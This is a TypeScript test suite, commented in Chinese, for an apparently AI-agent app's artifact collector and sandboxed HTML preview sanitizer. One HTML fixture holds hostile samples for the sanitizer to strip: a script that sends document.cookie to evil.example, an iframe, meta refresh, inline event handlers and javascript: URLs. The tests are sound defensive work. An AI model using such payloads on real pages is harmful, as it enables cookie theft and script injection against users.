// 任务成果归集与结果预览
//
// 重点验证两件事：
//   1. 成果是会话运行数据的纯投影，去重与上限都必须如实（不静默丢条）；
//   2. 内嵌预览绝不执行脚本、绝不联网 —— 清洗层负责报告移除了什么，
//      沙箱与 CSP 负责兜住清洗的漏网之鱼。
import assert from 'node:assert/strict';

let response: unknown = { success: true, data: '' };
const calls: Array<{ command: string; args: Record<string, unknown> }> = [];
(globalThis as any).window = {
  __TAURI_INTERNALS__: {
    invoke: async (command: string, args: Record<string, unknown>) => {
      if (command === 'prepare_process_action') return '1'.repeat(64); if (command === 'discard_process_action') return;
      calls.push({ command, args });
      return response;
    },
  },
};

const preview = await import('../api/artifactPreview');
const artifacts = await import('../api/artifacts');

// ── 一、预览类型判定 ─────────────────────────────────────────────
assert.equal(preview.classifyPreview('dist/index.html').kind, 'html');
assert.equal(preview.classifyPreview('docs/README.MD').kind, 'markdown', '扩展名大小写不敏感');
assert.equal(preview.classifyPreview('reports/out.json').kind, 'text');
assert.equal(preview.classifyPreview('src/Sorts.java').kind, 'text', 'Java 源码以纯文本安全预览');
assert.equal(preview.classifyPreview('src/main.ts').kind, 'text');
assert.equal(preview.classifyPreview('assets/logo.png').kind, 'image');
assert.equal(preview.classifyPreview('assets/clip.mp4').kind, 'none', '普通 MP4 不因扩展名自动开放预览');
assert.equal(preview.classifyPreview('src/main.ts').kind, 'text', '源码预览限定为只读文本');
assert.equal(preview.classifyPreview('archive.tar.gz').kind, 'none', '只看最后一段扩展名');
assert.equal(preview.classifyPreview('icon.svg').kind, 'image', 'SVG 必须净化后在空沙箱预览，不作为未净化位图加载');
assert.equal(preview.classifyPreview('eat.mp3').kind, 'audio');
assert.match(preview.classifyPreview('Makefile').reason!, /没有扩展名/);
assert.equal(preview.previewExtension('C:\\repo\\dist\\index.html'), 'html', 'Windows 路径同样解析');
assert.equal(preview.previewExtension('.gitignore'), '', '点开头的文件名不算扩展名');

// ── 二、HTML 清洗 ────────────────────────────────────────────────
const dirty = [
  '<h1>报告</h1>',
  '<script>fetch("https://evil.example/" + document.cookie)</script>',
  '<script src="https://cdn.example/x.js"></script>',
  '<iframe src="https://evil.example"></iframe>',
  '<object data="x.swf"></object>',
  '<embed src="x.swf">',
  '<link rel="stylesheet" href="https://evil.example/a.css">',
  '<base href="https://evil.example/">',
  '<meta http-equiv="refresh" content="0;url=https://evil.example">',
  '<img src="ok.png" onerror="steal()">',
  '<div ONCLICK="x()">内容</div>',
  '<a href="javascript:alert(1)">点我</a>',
  '<form action="vbscript:doit"><input name="a"></form>',
  '<style>body{background:url(https://evil.example/p.png)}</style>',
  '<p>正文保留</p>',
].join('');
const { html, removed } = preview.sanitizePreviewHtml(dirty);
for (const forbidden of ['<script', '<iframe', '<object', '<embed', '<link', '<base', 'http-equiv="refresh"', 'onerror', 'ONCLICK', 'javascript:', 'vbscript:', 'document.cookie']) {
  assert(!html.includes(forbidden), `清洗后不得残留 ${forbidden}`);
}
assert(html.includes('<h1>报告</h1>'), '正常内容必须保留');
assert(html.includes('<p>正文保留</p>'));
assert(html.includes('<style>'), '内联样式保留，靠 CSP 阻断它发起的请求');
assert(html.includes('href="about:blank"'), '可执行 URL 被替换为 about:blank');
assert(html.includes('action="about:blank"'));
const removedText = removed.join('｜');
for (const category of ['<script> 元素', '<iframe> 元素', 'meta refresh 跳转', '内联事件处理器', '可执行 URL']) {
  assert(removedText.includes(category), `移除类别必须如实报告：${category}`);
}
assert(removedText.includes('onclick') && removedText.includes('onerror'), '逐个列出被移除的事件属性');
assert.deepEqual(preview.sanitizePreviewHtml(html).html, html, '清洗是幂等的');
const clean = preview.sanitizePreviewHtml('<p>干净内容</p>');
assert.equal(clean.html, '<p>干净内容</p>');
assert.deepEqual(clean.removed, [], '没有可执行内容时不虚报移除项');
assert(!preview.sanitizePreviewHtml('<script src="x.js">').html.includes('<script'), '未闭合脚本标签同样移除');

// ── 三、预览外壳 ─────────────────────────────────────────────────
const document = preview.wrapPreviewDocument('<p>x</p>');
assert(document.startsWith('<!DOCTYPE html>'));
assert(document.includes('<p>x</p>'));
assert(document.includes('Content-Security-Policy'));
assert(document.includes(preview.PREVIEW_CSP));
assert(preview.PREVIEW_CSP.includes("default-src 'none'"), '默认阻断一切外部请求');
assert(preview.PREVIEW_CSP.includes('form-action'), '表单提交也要阻断');

// ── 四、成果归集 ─────────────────────────────────────────────────
const activity = {
  runId: 1, workspacePath: 'D:/repo', ended: true, startedAt: 0, updatedAt: 0,
  entries: [
    { id: 1, kind: 'tool', phase: 'coding', label: '写入文件', tool: 'write_file', file: 'dist/index.html', status: 'completed', startedAt: 1 },
    { id: 2, kind: 'tool', phase: 'coding', label: '替换代码', tool: 'replace_text', file: 'dist/index.html', status: 'completed', startedAt: 2 },
    { id: 3, kind: 'tool', phase: 'coding', label: '写入文件', tool: 'write_file', file: 'src/main.ts', status: 'completed', startedAt: 3 },
    { id: 12, kind: 'tool', phase: 'coding', label: '修改代码文件', tool: 'replace_text', file: 'src\\main.ts', status: 'completed', startedAt: 3.5 },
    { id: 13, kind: 'tool', phase: 'coding', label: '写入 Windows 路径', tool: 'write_file', file: 'C:/repo/src/Case.java', status: 'completed', startedAt: 3.75 },
    { id: 14, kind: 'tool', phase: 'coding', label: '覆盖 Windows 路径', tool: 'replace_text', file: 'c:\\REPO\\SRC\\CASE.JAVA', status: 'completed', startedAt: 3.8 },
    { id: 4, kind: 'tool', phase: 'coding', label: '写入文件', tool: 'write_file', file: 'src/locked.ts', status: 'failed', startedAt: 4 },
    { id: 5, kind: 'tool', phase: 'coding', label: '创建目录', tool: 'create_dir', file: 'src/generated', status: 'completed', startedAt: 5 },
    { id: 6, kind: 'tool', phase: 'coding', label: '写入文件', tool: 'write_file', file: 'src/Sorts.java', status: 'failed', startedAt: 6 },
    { id: 7, kind: 'tool', phase: 'coding', label: '写入文件', tool: 'write_file', file: 'src/Sorts.java', status: 'completed', startedAt: 7 },
    { id: 8, kind: 'tool', phase: 'reading', label: '读取文件', tool: 'read_file', file: 'src/main.ts', status: 'completed', startedAt: 8 },
    { id: 15, kind: 'tool', phase: 'coding', label: '删除文件', tool: 'delete_file', file: 'src/Case.java', status: 'completed', startedAt: 8.5 },
    { id: 16, kind: 'tool', phase: 'coding', label: '重新创建文件失败', tool: 'write_file', file: 'src/Case.java', status: 'failed', startedAt: 8.6 },
    { id: 17, kind: 'tool', phase: 'coding', label: '重建文件成功', tool: 'write_file', file: 'src/Case.java', status: 'completed', startedAt: 8.7 },
    { id: 18, kind: 'tool', phase: 'coding', label: '删除文件', tool: 'delete_file', file: 'src/Removed.java', status: 'completed', startedAt: 8.8 },
    { id: 19, kind: 'tool', phase: 'coding', label: '重建文件失败', tool: 'write_file', file: 'src/Removed.java', status: 'failed', startedAt: 8.9 },
    { id: 20, kind: 'tool', phase: 'coding', label: '删除文件', tool: 'delete_file', file: 'src/Gone.java', status: 'completed', startedAt: 8.95 },
    { id: 9, kind: 'tool', phase: 'running', label: '执行命令', tool: 'exec_command', status: 'completed', startedAt: 9, exitCode: 0, commandEvidence: { command: 'npm run build', cwd: 'D:/repo', truncated: false } },
    { id: 10, kind: 'tool', phase: 'running', label: '执行命令', tool: 'exec_command', status: 'failed', startedAt: 10, exitCode: 1, commandEvidence: { command: 'npm test', cwd: 'D:/repo', truncated: false } },
    { id: 11, kind: 'tool', phase: 'running', label: '执行命令', tool: 'exec_command', status: 'completed', startedAt: 11, exitCode: 0, commandEvidence: { command: 'npm test', cwd: 'D:/repo', truncated: false } },
  ],
  omittedEntries: 0, failedTools: 2, blockedTools: 0,
} as any;
const verification = {
  status: 'failed', command: 'npm test', exitCode: 1, testFailureCount: 2, attempts: 2,
  checks: [
    { status: 'passed', command: 'npm run build', exitCode: 0 },
    { status: 'failed', command: 'npm test', exitCode: 1, testFailureCount: 2, attempts: 2 },
  ],
} as any;
const list = artifacts.collectTaskArtifacts({ activity, verification });
const of = (kind: string) => list.filter(item => item.kind === kind);
assert.equal(of('change').length, 5, '同路径的斜杠与 Windows 大小写别名合并；删除后重建按最终状态显示');
assert.equal(of('directory').length, 1, '新建目录单独归类，不计入文件数');
assert.equal(of('deletion').length, 1, '最终成功删除的目标单独归类');
assert.equal(of('attempt').length, 2, '未解决的失败操作作为需检查项保留，重建成功会清除同路径问题');
assert.equal(of('command').length, 2, '同一命令重复执行合并为一条');
assert.equal(of('verification').length, 2, '逐项列出验证检查');

const htmlChange = of('change').find(item => item.title === 'dist/index.html')!;
assert.equal(htmlChange.detail, '替换 · 2 次', '保留最终操作类型与总次数');
assert.equal(htmlChange.preview, 'html', '可预览的改动才给预览入口');
assert.equal(htmlChange.status, 'ok');
const caseChange = of('change').find(item => item.path === 'C:/repo/src/Case.java')!;
assert.equal(caseChange.detail, '替换 · 2 次', 'Windows 盘符路径斜杠与大小写别名归为同一文件');
const javaChange = of('change').find(item => item.title === 'src/Sorts.java')!;
assert.equal(javaChange.status, 'ok', '失败后重试成功时以当前文件状态为准');
assert.equal(javaChange.preview, 'text', 'Java 源码可安全内嵌预览');
const tsChange = of('change').find(item => item.title === 'src/main.ts')!;
assert.equal(tsChange.preview, 'text', '源码扩展名进入文本预览白名单');
assert(!of('change').some(item => item.title === 'src/main.ts' && item.detail === '读取'), '只读工具不计入改动');
assert.match(of('attempt')[0].detail!, /需检查|失败/);

const successfulCommand = of('command').find(item => item.title === 'npm test')!;
assert.equal(successfulCommand.status, 'ok', '重复命令显示最后一次执行结果');
assert.match(successfulCommand.detail!, /最终退出码 0/);
assert.match(successfulCommand.detail!, /执行 2 次/);
assert.match(successfulCommand.detail!, /历史失败 1 次/);
assert.equal(of('command').find(item => item.title === 'npm run build')!.status, 'ok');

assert.equal(of('verification')[0].status, 'ok');
assert.match(of('verification')[1].detail!, /未通过/);
assert.match(of('verification')[1].detail!, /2 个失败测试/);
assert.match(of('verification')[1].detail!, /2 次尝试/);

assert.deepEqual(artifacts.collectTaskArtifacts({}), [], '没有运行数据时不编造成果');

const { createActivityStore } = await import('../api/agentActivity');
const { restoreActivity } = await import('../api/activityPersistence');
const batchStore = createActivityStore(() => 1000);
const batchRun = batchStore.begin('batch:artifacts', 'D:/repo');
const batchTool = { name: 'batch_replace', arguments: { edits: [{ path: 'sort.mjs', search: 'old', replacement: 'new' }] } };
batchRun.toolStarted(batchTool);
batchRun.toolFinished(batchTool, { success: true, result: { status: 'committed', changed: ['sort.mjs', 'index.html'], reverted: [], conflicts: [] } });
const batchArtifacts = artifacts.collectTaskArtifacts({ activity: batchStore.get('batch:artifacts') });
assert.deepEqual(batchArtifacts.filter(item => item.kind === 'change').map(item => item.path), ['sort.mjs', 'index.html'], '真实活动链路必须保留批量编辑实际提交的文件入口');
assert.equal(batchArtifacts.find(item => item.path === 'index.html')?.preview, 'html');
assert.equal(batchArtifacts.find(item => item.path === 'sort.mjs')?.detail, '批量替换');
assert.equal(batchStore.get('batch:artifacts')?.entries.at(-1)?.phase, 'coding');
batchRun.finish('attention', '待验证');
const restoredBatch = restoreActivity(JSON.parse(JSON.stringify(batchStore.get('batch:artifacts'))))!;
assert.deepEqual(artifacts.collectTaskArtifacts({ activity: restoredBatch }), batchArtifacts, '活动恢复保留批量文件证据，不重放工具');
const batchScenario = (tool: { name: string; arguments: Record<string, unknown> }, result: { success: boolean; result?: unknown }, started = true) => {
  const activityStore = createActivityStore(() => 1000);
  const handle = activityStore.begin('batch:case', 'D:/repo');
  if (started) handle.toolStarted(tool);
  handle.toolFinished(tool, result);
  return activityStore.get('batch:case')!;
};
const batchReport = { status: 'committed', changed: ['sort.mjs', 'index.html'], reverted: [], conflicts: [] };
const batchChanges = (trace: Parameters<typeof artifacts.collectTaskArtifacts>[0]['activity']) => artifacts.collectTaskArtifacts({ activity: trace }).filter(item => item.kind === 'change');
const renameTrace = batchScenario({ name: 'rename_symbol', arguments: { path: 'unrelated.ts', preview_id: 'fixture' } }, { success: true, result: batchReport });
assert.deepEqual(batchChanges(renameTrace).map(item => item.path), ['sort.mjs', 'index.html'], '重命名只使用实际报告，不使用预演目标或参数路径猜测');
assert.equal(batchChanges(renameTrace)[0].detail, '重命名符号');
assert.equal(batchChanges(batchScenario(batchTool, { success: true, result: { ...batchReport, changed: ['sort.mjs', 'sort.mjs'] } })).length, 1, '重复路径不虚增操作次数');
assert.deepEqual(batchChanges(batchScenario(batchTool, { success: true, result: { ...batchReport, changed: [] } })), [], '无变化批次不编造成果');
assert.deepEqual(batchChanges(batchScenario({ name: 'rename_symbol', arguments: { dry_run: true } }, { success: true, result: batchReport })), [], '预演即使带有相似字段也不作为文件变更');
assert.deepEqual(batchChanges(batchScenario(batchTool, { success: true })), [], '没有提交报告不从编辑参数补猜成功');
assert.deepEqual(batchChanges(batchScenario(batchTool, { success: true, result: batchReport }, false)), [], '没有实际开始记录不接受孤立的批次成功回调');
assert.deepEqual(batchChanges(batchScenario({ name: 'exec_command', arguments: { cmd: 'fixture' } }, { success: true, result: { ...batchReport, exit_code: 0, workspace_changes: { complete: true, total: 1, paths: ['missing.mjs'] } } })), [], '命令路径可能已删除，不冒充可打开文件');
const commandReport = { paths: ['command.mjs', 'removed.mjs', 'directory.mjs', 'link.mjs'], total: 4, complete: true,
  entries: [{ path: 'command.mjs', kind: 'file' }, { path: 'removed.mjs', kind: 'removed' }, { path: 'directory.mjs', kind: 'other' }, { path: 'link.mjs', kind: 'other' }] };
const commandTrace = batchScenario({ name: 'exec_command', arguments: { cmd: 'fixture' } }, { success: true, result: { exit_code: 0, workspace_changes: commandReport } });
const commandArtifacts = artifacts.collectTaskArtifacts({ activity: commandTrace });
assert.deepEqual(commandArtifacts.filter(item => item.kind === 'change').map(item => item.path), ['command.mjs'], '命令生成的普通文件必须进入成果入口，删除、目录和链接不能冒充文件');
assert.equal(commandArtifacts.find(item => item.path === 'command.mjs')?.preview, 'text');
assert.match(commandArtifacts.find(item => item.path === 'command.mjs')?.detail ?? '', /命令后检测到文件变更.*尚须项目验证/);
assert.ok(commandArtifacts.some(item => item.kind === 'deletion' && item.path === 'removed.mjs'));
assert.deepEqual(commandArtifacts.filter(item => item.kind === 'attempt').map(item => item.path), ['directory.mjs', 'link.mjs']);
assert.deepEqual(artifacts.collectTaskArtifacts({ activity: restoreActivity(JSON.parse(JSON.stringify(commandTrace))) }), commandArtifacts, '活动恢复保留命令文件类型，不执行原命令');
const commandTool = { name: 'exec_command', arguments: { cmd: 'fixture', args: ['generate'] } };
const commandCase = (report: unknown, success = true, exit_code: number | null = 0, cancelled = false) =>
  batchScenario(commandTool, { success, result: { exit_code, cancelled, workspace_changes: report } });
const fileReport = { paths: ['command.mjs'], total: 1, complete: true, entries: [{ path: 'command.mjs', kind: 'file' }] };
for (const trace of [commandCase(fileReport, false, 1), commandCase(fileReport, true, 1), commandCase(fileReport, false, null, true)]) {
  const projected = artifacts.collectTaskArtifacts({ activity: trace });
  assert.equal(projected.filter(item => item.kind === 'change').length, 1, '失败或取消不抹掉已检测的现存文件');
  assert.match(projected.find(item => item.kind === 'change')?.detail ?? '', /命令未成功结束/);
  assert.notEqual(projected.find(item => item.kind === 'command')?.status, 'ok', '可查看文件不能把失败或取消命令改成成功');
  assert.deepEqual(artifacts.collectTaskArtifacts({ activity: restoreActivity(JSON.parse(JSON.stringify(trace))) }), projected, '失败和取消的实际文件记录可恢复');
}
assert.equal(batchChanges(batchScenario(commandTool, { success: true, result: { exit_code: 0, workspace_changes: fileReport } }, false)).length, 0, '没有开始事件不接受命令成功报告');
const missingExit = artifacts.collectTaskArtifacts({ activity: commandCase(fileReport, true, null) });
assert.match(missingExit.find(item => item.kind === 'change')?.detail ?? '', /命令未成功结束/, '没有退出码不声称命令成功');
const partialCommand = commandCase({ ...fileReport, complete: false });
assert.equal(batchChanges(partialCommand).length, 0, '部分扫描不能附带可打开文件');
assert.ok(artifacts.collectTaskArtifacts({ activity: partialCommand }).some(item => /检测未完成/.test(item.detail ?? '') && item.status === 'pending'));
const omittedCommand = commandCase({ ...fileReport, total: 7 });
assert.equal(batchChanges(omittedCommand).length, 1, '有省略的完整扫描仍保留已确认的文件');
assert.ok(artifacts.collectTaskArtifacts({ activity: omittedCommand }).some(item => /另有 6 项变更未列出/.test(item.detail ?? '')));
const priorCommandWrite = { ...activity.entries[0], file: 'command.mjs', tool: 'write_file' };
const removedCommand = commandCase({ paths: ['command.mjs'], total: 1, complete: true, entries: [{ path: 'command.mjs', kind: 'removed' }] });
const combinedCommand = (trace: typeof commandTrace, earlier = priorCommandWrite) => ({ ...trace, entries: [earlier, ...trace.entries] });
assert.equal(batchChanges(combinedCommand(removedCommand)).length, 0, '命令删除优先于此前写入');
assert.ok(artifacts.collectTaskArtifacts({ activity: combinedCommand(removedCommand) }).some(item => item.kind === 'deletion'));
assert.equal(batchChanges(combinedCommand(commandCase({ ...fileReport, entries: [{ path: 'command.mjs', kind: 'other' }] }))).length, 0, '文件变目录或链接不能保留旧文件入口');
assert.equal(batchChanges(combinedCommand(commandCase({ ...fileReport, entries: [{ path: 'command.mjs', kind: 'unknown' }] }))).length, 0, '无法读取文件类型时不保留旧成功入口');
assert.equal(batchChanges(combinedCommand(partialCommand)).length, 0, '不完整扫描不能复用之前成功文件');
const legacyCommand = commandCase({ paths: ['command.mjs'], total: 1, complete: true });
assert.equal(batchChanges(combinedCommand(legacyCommand)).length, 0, '旧报告缺少类型时不能从路径猜文件仍存在');
assert.ok(artifacts.collectTaskArtifacts({ activity: legacyCommand }).some(item => item.path === 'command.mjs' && item.kind === 'attempt'));
const unresolvedWrite = { ...priorCommandWrite, status: 'failed' };
assert.ok(artifacts.collectTaskArtifacts({ activity: combinedCommand(commandCase(fileReport), unresolvedWrite) }).some(item => item.kind === 'attempt' && item.path === 'command.mjs'), '命令检测到文件不能清除原修改失败');
const actualRewrite = { ...priorCommandWrite, id: 100, startedAt: 100 };
assert.equal(batchChanges({ ...partialCommand, entries: [...partialCommand.entries, actualRewrite] }).length, 1, '后续实际写入可重新提供本轮文件入口');
assert.equal(batchChanges({ ...commandTrace, entries: [...commandTrace.entries, { ...actualRewrite, tool: 'delete_file' }] }).length, 0, '后续明确删除移除命令文件入口');
const { restoreCommandFileEvidence } = await import('../api/commandFileEvidence');
assert.equal(restoreCommandFileEvidence({ ...fileReport, reason: 'private detail', stdout: 'private content' }), undefined, '完整报告携带失败原因时矛盾，整体拒绝');
assert.deepEqual(restoreCommandFileEvidence({ paths: [], total: 0, complete: false, reason: 'private detail', stdout: 'private content' }),
  { paths: [], total: 0, complete: false }, '不完整报告不复制源码、输出或非平台原始错误');
assert.deepEqual(restoreCommandFileEvidence({ paths: [], total: 0, complete: true }), { paths: [], total: 0, complete: true }, '旧的无变更报告继续兼容');
for (const invalid of [
  { ...fileReport, paths: ['../outside.mjs'] }, { ...fileReport, paths: ['C:/outside.mjs'] },
  { ...fileReport, paths: ['bad\npath.mjs'] }, { ...fileReport, paths: ['bad\u202epath.mjs'] },
  { ...fileReport, paths: ['same.mjs', 'same.mjs'], total: 2 }, { ...fileReport, total: 0 },
  { ...fileReport, total: 1.5 }, { ...fileReport, total: 40_001 }, { ...fileReport, complete: 'true' },
  { ...fileReport, paths: Array.from({ length: 65 }, (_, index) => `${index}.mjs`), total: 65 },
  { ...fileReport, entries: [] }, { ...fileReport, entries: [{ path: 'mismatch.mjs', kind: 'file' }] },
  { ...fileReport, entries: [{ path: 'command.mjs', kind: 'directory' }] },
]) assert.equal(restoreCommandFileEvidence(invalid), undefined, '矛盾、无效或超限文件记录整体拒绝');
const invalidCommand = commandCase({ ...fileReport, entries: [] });
assert.equal(batchChanges(combinedCommand(invalidCommand)).length, 0, '无效报告阻止旧成功文件沿用');
assert.ok(artifacts.collectTaskArtifacts({ activity: invalidCommand }).some(item => /检测未完成/.test(item.detail ?? '')));
const unfinishedCommand = restoreActivity({ ...commandTrace, entries: commandTrace.entries.map(entry => entry.tool === 'exec_command' ? { ...entry, status: 'running' } : entry) })!;
assert.ok(unfinishedCommand.entries.every(entry => !entry.commandFiles), '未收到最终报告的历史命令不恢复文件证据');
const nonCommand = restoreActivity({ ...commandTrace, entries: commandTrace.entries.map(entry => ({ ...entry, tool: 'read_file' })) })!;
assert.ok(nonCommand.entries.every(entry => !entry.commandFiles), '其他工具不能伪造命令文件证据');

const committedError = artifacts.collectTaskArtifacts({ activity: batchScenario(batchTool, { success: false, result: batchReport }) });
assert.equal(committedError.filter(item => item.kind === 'change').length, 2, '取消通知异常不能抹掉真实提交');
assert.ok(committedError.some(item => item.kind === 'attempt' && /已提交.*异常/.test(item.detail ?? '') && item.status === 'failed'), '真实提交与工具异常同时保留');
const rolledBackTrace = batchScenario(batchTool, { success: true, result: { ...batchReport, status: 'rolled_back', reverted: ['sort.mjs', 'index.html'] } });
assert.equal(rolledBackTrace.entries.at(-1)?.status, 'failed', '外层成功不能把回退标成提交成功');
assert.equal(batchChanges(rolledBackTrace).length, 0);
assert.ok(artifacts.collectTaskArtifacts({ activity: rolledBackTrace }).some(item => /已回退/.test(item.detail ?? '')));
const recoveryTrace = batchScenario(batchTool, { success: false, result: { ...batchReport, status: 'recovery_required', conflicts: ['sort.mjs'] } });
const priorBatchWrite = { ...activity.entries[0], file: 'sort.mjs', tool: 'write_file' };
const recoveryArtifacts = artifacts.collectTaskArtifacts({ activity: { ...recoveryTrace, entries: [priorBatchWrite, ...recoveryTrace.entries] } });
assert.equal(recoveryArtifacts.filter(item => item.kind === 'change').length, 0, '恢复冲突不得继续展示先前成功文件');
assert.ok(recoveryArtifacts.some(item => item.kind === 'attempt' && item.path === 'sort.mjs' && /恢复未完成/.test(item.detail ?? '')));
const rollbackArtifacts = artifacts.collectTaskArtifacts({ activity: { ...rolledBackTrace, entries: [priorBatchWrite, ...rolledBackTrace.entries] } });
assert.equal(rollbackArtifacts.filter(item => item.kind === 'change').length, 1, '完整回退不抹掉批次之前的独立成功写入');
const rewroteBatch = artifacts.collectTaskArtifacts({ activity: { ...batchStore.get('batch:artifacts')!, entries: [...batchStore.get('batch:artifacts')!.entries, { ...priorBatchWrite, id: 100, tool: 'delete_file' }] } });
assert.ok(!rewroteBatch.some(item => item.kind === 'change' && item.path === 'sort.mjs'), '批量提交后删除不能留下可打开入口');
assert.ok(rewroteBatch.some(item => item.kind === 'deletion' && item.path === 'sort.mjs'));
const { restoreBatchFileEvidence } = await import('../api/batchFileEvidence');
for (const changed of [['../outside.mjs'], ['C:/outside.mjs'], ['bad\npath.mjs'], ['bad\u202epath.mjs'], Array.from({ length: 61 }, (_, index) => `${index}.mjs`)]) {
  assert.equal(restoreBatchFileEvidence({ ...batchReport, changed }), undefined, '无效或超限证据整体拒绝，不截断路径伪造身份');
}
assert.equal(restoreBatchFileEvidence({ ...batchReport, conflicts: ['sort.mjs'] }), undefined, '带冲突的矛盾提交不接受');
assert.deepEqual(restoreBatchFileEvidence({ ...batchReport, error: 'private detail', content: 'private source' }), batchReport, '只保留有界文件证据，不保留正文和错误');
const pendingBatch = { ...restoredBatch, entries: restoredBatch.entries.map(entry => entry.tool === 'batch_replace' ? { ...entry, status: 'running' as const } : entry) };
assert.equal(batchChanges(pendingBatch).length, 0, '未完成活动不能附带成功批次成果');
const runningBatch = restoreActivity({ ...restoredBatch, entries: restoredBatch.entries.map(entry => entry.tool === 'batch_replace' ? { ...entry, status: 'running' } : entry) })!;
assert.equal(batchChanges(runningBatch).length, 0, '未收尾的历史活动不能带入成功批次证据');
const unsupportedBatch = restoreActivity({ ...restoredBatch, entries: restoredBatch.entries.map(entry => ({ ...entry, tool: 'read_file' })) })!;
assert.ok(unsupportedBatch.entries.every(entry => !entry.batchFiles), '其他工具的伪造批次字段不恢复');

const carriedFile = { id: 'change:sort.mjs', kind: 'change' as const, path: 'sort.mjs', title: 'sort.mjs', status: 'ok' as const, preview: 'text' as const, detail: '写入' };
const continuedDelivery = { required: true, changedPaths: ['sort.mjs'] };
const artifactContinuation = {
  sessionId: 'artifact-session', workspacePath: 'D:/repo',
  state: { version: 1 as const, sessionId: 'artifact-session', taskId: 'task:sort', workspace: 'D:/repo', edits: [], commands: [], delivery: continuedDelivery },
  messages: [{ t: 'text' as const, runId: 'artifact-session:1', taskWorkspacePath: 'D:/repo', delivery: continuedDelivery, artifacts: [carriedFile] }],
};
const checkedArtifacts = artifacts.collectTaskArtifacts({ verification: { status: 'passed', command: 'node sort.test.mjs' }, delivery: continuedDelivery, continuation: artifactContinuation });
assert.equal(checkedArtifacts.filter(item => item.kind === 'change').length, 1, '只重新检查的续做结果仍须保留原文件入口');
assert.equal(checkedArtifacts.find(item => item.kind === 'change')?.path, 'sort.mjs');
assert.equal(checkedArtifacts.find(item => item.kind === 'change')?.detail, '沿用原任务成果 · 本轮未重新写入');
assert.equal(carriedFile.detail, '写入', '继承只创建展示快照，不修改原消息');
const continuedSource = { delivery: continuedDelivery, continuation: artifactContinuation };
const fileCount = (source: Parameters<typeof artifacts.collectTaskArtifacts>[0]) => artifacts.collectTaskArtifacts(source).filter(item => item.kind === 'change').length;
assert.equal(fileCount({ ...continuedSource, activity: partialCommand }), 0, '扫描未完成时即使旧交付路径仍在，也不能复活上轮文件');
assert.equal(fileCount({ ...continuedSource, activity: invalidCommand }), 0, '报告无效时不沿用旧成功文件');
assert.deepEqual(artifacts.collectTaskArtifacts({ ...continuedSource, activity: omittedCommand }).filter(item => item.kind === 'change').map(item => item.path), ['command.mjs'], '省略记录不影响已确认文件，但不沿用可能已被遗漏删除的原文件');
for (const continuation of [
  { ...artifactContinuation, state: undefined },
  { ...artifactContinuation, sessionId: 'other-session' },
  { ...artifactContinuation, workspacePath: 'D:/repo/other' },
  { ...artifactContinuation, state: { ...artifactContinuation.state, taskId: '' } },
  { ...artifactContinuation, state: { ...artifactContinuation.state, delivery: { required: true, changedPaths: [] } } },
  { ...artifactContinuation, messages: [{ ...artifactContinuation.messages[0], taskWorkspacePath: 'D:/elsewhere' }] },
  { ...artifactContinuation, messages: [{ ...artifactContinuation.messages[0], delivery: { required: true, changedPaths: [] } }] },
  { ...artifactContinuation, messages: [{ ...artifactContinuation.messages[0], runId: undefined }] },
  { ...artifactContinuation, messages: [...artifactContinuation.messages, { t: 'text' as const, runId: 'artifact-session:new', taskWorkspacePath: 'D:/repo' }] },
]) assert.equal(fileCount({ ...continuedSource, continuation }), 0, '新任务、目录或最近结果不匹配时不能捞取旧成果');
assert.equal(fileCount({ ...continuedSource, delivery: { required: true, changedPaths: [] } }), 0, '已撤销的交付路径不恢复');
assert.equal(fileCount({ ...continuedSource, continuation: { ...artifactContinuation, state: { ...artifactContinuation.state,
  edits: [['edit', { tool: 'replace_text', path: 'sort.mjs', blocked: false }]] } } }), 0, '未恢复的编辑失败不能沿用成功文件');
assert.equal(fileCount({ ...continuedSource, continuation: { ...artifactContinuation,
  remainingEdits: [['batch', { tool: 'batch_replace', path: 'sort.mjs', blocked: false }]] } }), 0, '本轮批量修改失败即使活动没有单文件记录，也不能沿用成功文件');
const localActivity = (tool: string, status: string) => ({ ...activity, entries: [
  { id: 100, kind: 'tool', tool, file: 'sort.mjs', phase: 'coding', label: tool, status, startedAt: 100 },
] }) as any;
for (const [tool, status] of [['delete_file', 'completed'], ['write_file', 'failed'], ['replace_text', 'blocked'], ['write_file', 'pending'], ['create_dir', 'completed']]) {
  const collected = artifacts.collectTaskArtifacts({ ...continuedSource, activity: localActivity(tool, status) });
  assert.equal(collected.filter(item => item.kind === 'change').length, 0, `${tool}/${status}不能被旧成功文件遮盖`);
  assert.ok(collected.some(item => ['deletion', 'attempt', 'directory'].includes(item.kind)), '保留当前删除、失败或目录状态');
}
const rewritten = artifacts.collectTaskArtifacts({ ...continuedSource, activity: localActivity('write_file', 'completed') });
assert.equal(rewritten.filter(item => item.kind === 'change').length, 1);
assert.equal(rewritten[0].detail, '写入', '本轮真实写入优先且不重复计数');
assert.equal(fileCount({ ...continuedSource, activity: { ...activity, workspacePath: 'D:/elsewhere', entries: [] } }), 0);
assert.equal(fileCount({ ...continuedSource, activity: { ...activity, omittedEntries: 1, entries: [] } }), 0, '活动被截断时无法确认未遗漏删除，不沿用旧入口');
assert.equal(fileCount({ ...continuedSource, delivery: { required: true, changedPaths: ['SORT.MJS'] } }), 1, 'Windows路径大小写别名不丢失成果');
for (const latest of [
  { ...carriedFile, kind: 'deletion' as const }, { ...carriedFile, kind: 'attempt' as const, status: 'failed' as const },
]) assert.equal(fileCount({ ...continuedSource, continuation: { ...artifactContinuation,
  messages: [{ ...artifactContinuation.messages[0], artifacts: [latest, carriedFile] }] } }), 0, '上一结果的删除/失败也阻止成功复活');
const secondPass = artifacts.collectTaskArtifacts({ ...continuedSource, continuation: { ...artifactContinuation,
  messages: [{ ...artifactContinuation.messages[0], artifacts: checkedArtifacts }] } });
assert.equal(secondPass.filter(item => item.kind === 'change').length, 1, '连续只检查不复制累积相同成果');
assert.equal(secondPass[0].detail, '沿用原任务成果 · 本轮未重新写入');
const generatedCarried = { ...carriedFile, path: 'clip.mp4', preview: 'video' as const, generated: {
  path: 'clip.mp4', kind: 'video' as const, bytes: 16, sha256: 'fixture-hash', mime: 'video/mp4',
  endpointId: 'fixture', model: 'fixture-video', prompt: 'offline', costBasis: 'unknown' as const,
} };
const generatedDelivery = { required: true, changedPaths: ['clip.mp4'] };
const generatedContinuation = { ...artifactContinuation, state: { ...artifactContinuation.state, delivery: generatedDelivery },
  messages: [{ ...artifactContinuation.messages[0], delivery: generatedDelivery, artifacts: [generatedCarried] }] };
const generatedCarry = artifacts.collectTaskArtifacts({ delivery: generatedDelivery, continuation: generatedContinuation });
assert.deepEqual(generatedCarry[0].generated, generatedCarried.generated, '原生成文件的哈希等验证元数据完整保留');
